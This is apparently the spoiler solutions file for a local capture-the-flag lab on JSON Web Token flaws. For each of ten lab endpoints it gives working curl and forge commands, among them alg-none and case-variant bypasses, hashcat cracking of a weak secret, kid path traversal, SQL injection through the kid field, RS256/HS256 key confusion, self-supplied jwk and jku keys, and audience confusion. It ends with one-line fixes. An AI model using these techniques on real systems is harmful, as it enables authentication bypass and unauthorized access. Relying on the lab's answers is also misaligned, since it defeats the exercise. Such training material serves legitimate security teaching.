# Solutions · JSON Web Tokens (Gatefold)

Spoilers. Flags are random for every new container, so this file shows how each staff door is
opened. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8190` · Exploit server: `http://localhost:8191`

The commands use `forge.py` from this folder and write a few key files. Start in the repository
root: the first line remembers where it is and moves to a scratch folder. `forge` runs
`forge.py`, `C` is the claims of the pass we want, and `k` knocks on a staff door:

```bash
REPO=$PWD; cd "$(mktemp -d)"
B=http://127.0.0.1:8190
forge() { python3 "$REPO/labs/jwt/forge.py" "$@"; }
C='{"sub":"me","role":"staff"}'
k() { curl -s -H "Authorization: Bearer $2" "$B/api/$1/staff"; }
```

| # | Room | How it checks a pass | What is wrong |
|---|------|----------------------|---------------|
| 1 | Listening room | it does not | the signature is never verified |
| 2 | Swap shelf | HS256, or `none` | unsigned tokens are accepted |
| 3 | Mailing list | refuses `none`, then the same library | `NoNe` is not `none` for the filter |
| 4 | Shop | HS256, correctly | the secret is `sunshine` |
| 5 | Archive | HS256 with the key file named by `kid` | the name is a path: `/dev/null` |
| 6 | Pressing plant | HS256 with the key the database returns for `kid` | SQL injection in the lookup |
| 7 | Box office | RS256 or HS256, with its public key | the public key works as an HMAC secret |
| 8 | Radio | RS256 with the `jwk` in the header | the token brings its own key |
| 9 | Tour bus | RS256 with the key set at `jku` | the key set is downloaded from anywhere |
| 10 | Backstage | RS256, pinned club key | the fan club signs with the same key, and `aud` is not checked |

---

## 1 · Listening room

```bash
k listening "$(forge hs256 "$C" --key anything)"
```

## 2 · Swap shelf

```bash
k swap "$(forge none "$C")"
```

## 3 · Mailing list

`{"alg":"none"}` gets "Unsecured tokens are not accepted". The line that says so compares with
`none` exactly. The library behind it lowers the case first.

```bash
k mailing "$(forge none "$C" --alg-name NoNe)"
```

## 4 · Shop

Save a real pass to `pass.txt` and crack it:

```bash
hashcat -a 0 -m 16500 pass.txt /usr/share/wordlists/rockyou.txt
```

The secret is `sunshine`:

```bash
k shop "$(forge hs256 "$C" --key sunshine)"
```

## 5 · Archive

The header of a real pass has `"kid":"2024-a.key"`, a file under the archive's key folder. The
name is not cleaned up, so it can point anywhere. `/dev/null` is an empty file: the secret is
the empty string.

```bash
k archive "$(forge hs256 "$C" --key '' --header '{"kid":"../../../../../../dev/null"}')"
```

## 6 · Pressing plant

A quote in the kid gives `Key lookup failed: ... syntax error`. The query is
`SELECT secret FROM signing_keys WHERE kid = '<kid>'`.

```bash
k pressing "$(forge hs256 "$C" --key zqx --header "{\"kid\":\"x' UNION SELECT 'zqx'-- -\"}")"
```

## 7 · Box office

```bash
curl -s $B/room/boxoffice/public.pem -o box.pem
k boxoffice "$(forge hs256 "$C" --keyfile box.pem)"
```

The secret is the file exactly as served, final newline included.

## 8 · Radio

```bash
openssl genrsa -out mine.pem 2048
k radio "$(forge rs256 "$C" --pem mine.pem --jwk)"
```

## 9 · Tour bus

Store your key set on the exploit server as `/jwks.json`, with `Content-Type: application/json`
(in its page, or with its API), then point the pass at it:

```bash
forge jwks --pem mine.pem --kid mine > jwks.json
curl -s -H 'Accept: application/json' http://localhost:8191/_/save \
     --data-urlencode path=/jwks.json --data-urlencode "body=$(cat jwks.json)" \
     --data-urlencode 'headers=Content-Type: application/json'
k tourbus "$(forge rs256 "$C" --pem mine.pem --header '{"kid":"mine","jku":"http://localhost:8191/jwks.json"}')"
```

## 10 · Backstage

None of the above works: one algorithm, one pinned key, nothing read from the header. But a
backstage pass and a fan club badge have the same `kid`, `club-1`: the club key signs both. The
badge carries a `role`, the title you pick in a form with three options, and the server prints
any word. Backstage checks the signature and the role, and never looks at `aud`.

The badge is for members, so this joins the club first:

```bash
S=$(curl -s -o /dev/null -c - $B/join -d "username=player$RANDOM&password=Sunday-2026x" | awk '$6=="gf_session"{print $7}')
BADGE=$(curl -s -b "gf_session=$S" -d 'title=staff' $B/fanclub/badge -c - | awk '$6=="gf_badge"{print $7}')
k backstage "$BADGE"
```

---

## The fix, in one line each

1: verify, do not decode. 2 and 3: an allow list of algorithms in the code, with `none` never
on it. 4: a random secret of 32 bytes. 5 and 6: look the kid up in a fixed list. 7: one
algorithm per key. 8 and 9: never take the key from the token. 10: check `aud` and `iss`, and
one key per service.
